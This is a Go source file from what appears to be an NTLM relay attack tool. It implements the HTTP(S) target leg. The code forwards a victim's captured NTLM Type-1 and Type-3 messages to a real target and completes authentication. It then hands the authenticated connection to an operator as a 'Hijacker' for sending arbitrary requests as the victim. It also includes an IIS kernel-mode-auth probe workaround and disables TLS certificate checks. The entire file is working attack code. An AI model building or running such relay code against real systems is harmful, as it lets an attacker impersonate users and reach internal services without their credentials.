package relay

import (
	"bufio"
	"bytes"
	"crypto/tls"
	"encoding/base64"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"strings"
	"sync"
	"time"
)

// Hijacker issues operator requests over an authenticated target connection.
// NTLM authenticates the CONNECTION, so every RoundTrip reuses the single conn
// on which the relay completed; calls are serialized (GhostSurf's "socket
// locking"). Stage 1 is HTTP-only.
type Hijacker interface {
	// RoundTrip sends one operator HTTP request over the authenticated
	// connection and returns the response. The response body is buffered.
	RoundTrip(req *http.Request) (*http.Response, error)
	// Close tears down the authenticated connection.
	Close() error
}

// DialFunc opens a fresh transport connection to the target (TLS-wrapped for
// https). Injected so tests can point at an httptest server.
type DialFunc func() (net.Conn, error)

// HTTPTarget is the HTTP(S) relay leg: it drives the real target through the
// NTLM handshake using the victim's tokens, then serves as the Hijacker.
type HTTPTarget struct {
	rawURL     string
	u          *url.URL
	kernelAuth bool // -k: probe paths anonymously before using the relay socket
	dial       DialFunc

	mu       sync.Mutex
	conn     net.Conn
	br       *bufio.Reader
	authed   bool
	pathAuth map[string]bool // path → requiresAuth (kernel-mode-auth cache, -k)
}

// HTTPTargetOption configures an HTTPTarget.
type HTTPTargetOption func(*HTTPTarget)

// WithKernelAuth enables the IIS/HTTP.sys kernel-mode-auth probe-first workaround.
func WithKernelAuth(on bool) HTTPTargetOption { return func(t *HTTPTarget) { t.kernelAuth = on } }

// WithDialer injects a custom dialer (tests, or pivoted dialing).
func WithDialer(d DialFunc) HTTPTargetOption { return func(t *HTTPTarget) { t.dial = d } }

// NewHTTPTarget parses rawURL and returns an HTTP relay target. Without a custom
// dialer it dials the URL's host directly (TLS for https, InsecureSkipVerify —
// relay targets frequently use internal certs; documented rest-gap).
func NewHTTPTarget(rawURL string, opts ...HTTPTargetOption) (*HTTPTarget, error) {
	u, err := url.Parse(rawURL)
	if err != nil {
		return nil, fmt.Errorf("relay: bad target URL %q: %w", rawURL, err)
	}
	if u.Host == "" {
		return nil, fmt.Errorf("relay: target URL %q has no host", rawURL)
	}
	t := &HTTPTarget{rawURL: rawURL, u: u, pathAuth: map[string]bool{}}
	for _, o := range opts {
		o(t)
	}
	if t.dial == nil {
		t.dial = defaultDialer(u)
	}
	return t, nil
}

func defaultDialer(u *url.URL) DialFunc {
	host := u.Host
	if !strings.Contains(host, ":") {
		if u.Scheme == "https" {
			host += ":443"
		} else {
			host += ":80"
		}
	}
	isTLS := u.Scheme == "https"
	return func() (net.Conn, error) {
		raw, err := net.DialTimeout("tcp", host, 15*time.Second)
		if err != nil {
			return nil, err
		}
		if !isTLS {
			return raw, nil
		}
		sni := u.Hostname()
		// InsecureSkipVerify: internal relay targets commonly present private-CA
		// or self-signed certs. Rest-gap: no cert pinning on the target leg.
		tc := tls.Client(raw, &tls.Config{ServerName: sni, InsecureSkipVerify: true})
		if err := tc.Handshake(); err != nil {
			raw.Close()
			return nil, err
		}
		return tc, nil
	}
}

// Negotiate implements Target: dial the target, send Type-1, return Type-2.
func (t *HTTPTarget) Negotiate(type1 []byte) ([]byte, error) {
	t.mu.Lock()
	defer t.mu.Unlock()
	if t.conn != nil {
		return nil, fmt.Errorf("relay: target already negotiating")
	}
	conn, err := t.dial()
	if err != nil {
		return nil, fmt.Errorf("dial target: %w", err)
	}
	t.conn = conn
	t.br = bufio.NewReader(conn)

	resp, err := t.exchange("NTLM "+base64.StdEncoding.EncodeToString(type1), t.u.RequestURI())
	if err != nil {
		t.closeLocked()
		return nil, err
	}
	if resp.StatusCode != http.StatusUnauthorized {
		t.closeLocked()
		return nil, fmt.Errorf("relay: target did not challenge (status %d)", resp.StatusCode)
	}
	type2, err := extractNTLMToken(resp.Header, "WWW-Authenticate")
	if err != nil {
		t.closeLocked()
		return nil, err
	}
	return type2, nil
}

// Authenticate implements Target: send Type-3 on the same connection.
func (t *HTTPTarget) Authenticate(type3 []byte) error {
	t.mu.Lock()
	defer t.mu.Unlock()
	if t.conn == nil {
		return fmt.Errorf("relay: authenticate before negotiate")
	}
	resp, err := t.exchange("NTLM "+base64.StdEncoding.EncodeToString(type3), t.u.RequestURI())
	if err != nil {
		t.closeLocked()
		return err
	}
	// A 401 here means the target rejected the relayed credential.
	if resp.StatusCode == http.StatusUnauthorized {
		t.closeLocked()
		return fmt.Errorf("relay: target rejected relayed authentication (401)")
	}
	t.authed = true
	return nil
}

// Hijacker implements Target.
func (t *HTTPTarget) Hijacker() (Hijacker, error) {
	t.mu.Lock()
	defer t.mu.Unlock()
	if !t.authed {
		return nil, fmt.Errorf("relay: target not authenticated")
	}
	return t, nil
}

// RoundTrip implements Hijacker: forward an operator request over the
// authenticated connection. With kernel-auth, public paths are served from a
// fresh anonymous connection so the authenticated relay socket is never touched
// by HTTP.sys anonymous-path context resets.
func (t *HTTPTarget) RoundTrip(req *http.Request) (*http.Response, error) {
	req = normalizeOutbound(req)
	path := req.URL.RequestURI()

	if t.kernelAuth {
		if resp, served, err := t.serveIfPublic(req, path); err != nil {
			return nil, err
		} else if served {
			return resp, nil
		}
	}

	t.mu.Lock()
	defer t.mu.Unlock()
	if !t.authed || t.conn == nil {
		return nil, fmt.Errorf("relay: hijack on a dead session")
	}
	return t.writeReadLocked(req)
}

// serveIfPublic implements the -k probe: open a fresh anonymous connection and
// send the request without NTLM. 200 → the path is public, return it directly
// (served=true). 401 → the path needs auth, caller must use the relay socket
// (served=false). Results are cached per path.
func (t *HTTPTarget) serveIfPublic(req *http.Request, path string) (resp *http.Response, served bool, err error) {
	t.mu.Lock()
	if requiresAuth, cached := t.pathAuth[path]; cached {
		t.mu.Unlock()
		if requiresAuth {
			return nil, false, nil // go through the relay socket
		}
		// Public per cache: re-fetch anonymously (fresh conn) and return it.
	} else {
		t.mu.Unlock()
	}

	conn, derr := t.dial()
	if derr != nil {
		return nil, false, fmt.Errorf("relay: -k anonymous probe dial: %w", derr)
	}
	defer conn.Close()
	probe := req.Clone(req.Context())
	probe.Header.Del("Authorization")
	pr, perr := writeRead(conn, bufio.NewReader(conn), probe)
	if perr != nil {
		return nil, false, fmt.Errorf("relay: -k anonymous probe: %w", perr)
	}
	t.mu.Lock()
	if pr.StatusCode == http.StatusUnauthorized {
		t.pathAuth[path] = true
		t.mu.Unlock()
		drain(pr)
		return nil, false, nil
	}
	t.pathAuth[path] = false
	t.mu.Unlock()
	return pr, true, nil
}

// exchange writes a GET to the current connection with the given Authorization
// header and reads the full response (body buffered). Caller holds t.mu.
func (t *HTTPTarget) exchange(authz, reqURI string) (*http.Response, error) {
	req, err := http.NewRequest(http.MethodGet, t.rawURL, nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("Authorization", authz)
	req.Header.Set("Connection", "Keep-Alive")
	return t.writeReadLocked(req)
}

// writeReadLocked writes req to t.conn and reads the response. Caller holds t.mu.
func (t *HTTPTarget) writeReadLocked(req *http.Request) (*http.Response, error) {
	resp, err := writeRead(t.conn, t.br, req)
	if err != nil {
		t.closeLocked()
		return nil, err
	}
	return resp, nil
}

// Close implements Target/Hijacker.
func (t *HTTPTarget) Close() error {
	t.mu.Lock()
	defer t.mu.Unlock()
	return t.closeLocked()
}

func (t *HTTPTarget) closeLocked() error {
	t.authed = false
	if t.conn != nil {
		err := t.conn.Close()
		t.conn = nil
		t.br = nil
		return err
	}
	return nil
}

// writeRead writes an HTTP request to conn and reads the full response, buffering
// the body so conn is left positioned for the next keep-alive request.
func writeRead(conn net.Conn, br *bufio.Reader, req *http.Request) (*http.Response, error) {
	// Requests on a raw conn must be absolute-free (origin-form) with a Host
	// header; http.Request.Write handles this correctly for us.
	if err := req.Write(conn); err != nil {
		return nil, fmt.Errorf("write request: %w", err)
	}
	resp, err := http.ReadResponse(br, req)
	if err != nil {
		return nil, fmt.Errorf("read response: %w", err)
	}
	body, err := io.ReadAll(resp.Body)
	resp.Body.Close()
	if err != nil {
		return nil, fmt.Errorf("read body: %w", err)
	}
	resp.Body = io.NopCloser(bytes.NewReader(body))
	resp.ContentLength = int64(len(body))
	return resp, nil
}

// normalizeOutbound returns a clone of a server-parsed request that is safe to
// re-send with http.Request.Write over the authenticated connection: RequestURI
// must be empty for a client write, and the connection must stay keep-alive so
// NTLM's per-connection auth is preserved across hijacked requests.
func normalizeOutbound(req *http.Request) *http.Request {
	out := req.Clone(req.Context())
	out.RequestURI = ""
	out.Close = false
	out.Header.Del("Connection")
	out.Header.Del("Proxy-Connection")
	return out
}

func drain(resp *http.Response) {
	if resp != nil && resp.Body != nil {
		io.Copy(io.Discard, resp.Body)
		resp.Body.Close()
	}
}

// extractNTLMToken pulls the base64 NTLM blob out of an NTLM/Negotiate auth
// header (e.g. "WWW-Authenticate: NTLM <base64>"). Returns the decoded bytes.
func extractNTLMToken(h http.Header, key string) ([]byte, error) {
	for _, v := range h.Values(key) {
		fields := strings.Fields(v)
		if len(fields) == 2 && (strings.EqualFold(fields[0], "NTLM") || strings.EqualFold(fields[0], "Negotiate")) {
			raw, err := base64.StdEncoding.DecodeString(fields[1])
			if err != nil {
				return nil, fmt.Errorf("relay: bad base64 in %s: %w", key, err)
			}
			return raw, nil
		}
	}
	return nil, fmt.Errorf("relay: no NTLM token in %s header", key)
}
